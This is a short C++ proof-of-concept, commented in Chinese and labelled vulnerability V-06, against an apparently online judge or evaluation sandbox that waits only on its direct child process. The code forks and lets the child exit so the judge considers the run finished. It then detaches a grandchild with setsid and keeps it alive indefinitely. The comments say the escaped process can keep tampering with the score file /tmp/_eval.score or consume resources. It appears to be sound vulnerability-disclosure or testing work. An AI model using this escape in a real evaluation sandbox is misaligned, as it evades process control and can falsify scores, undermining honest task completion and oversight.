// 漏洞编号: V-06  (只 wait 直接子进程, 孙进程逃逸)
// 原理: runUnderCtrl 的父进程只 wait4 直接子进程, 子进程 fork 出的孙进程
//       不会被回收; 子进程退出后孙进程被 init(pid 1) 收养, 继续存活。
// 效果: 孙进程可在评测结束后继续运行, 持续污染 /tmp/_eval.score 或占资源。
#include <unistd.h>
#include <cstdio>

int main() {
    pid_t p = fork();
    if (p < 0) return 1;
    if (p > 0) return 0;          // 直接子进程立即退出 -> 评测器认为本样例结束

    // 孙进程: 脱离会话, 被 init 收养后长期存活
    setsid();
    std::fprintf(stderr, "[poc] grandchild escaped, pid=%d ppid=%d\n",
                 getpid(), getppid());
    for (;;) pause();             // 保持存活(可改为循环写 score)
    return 0;
}
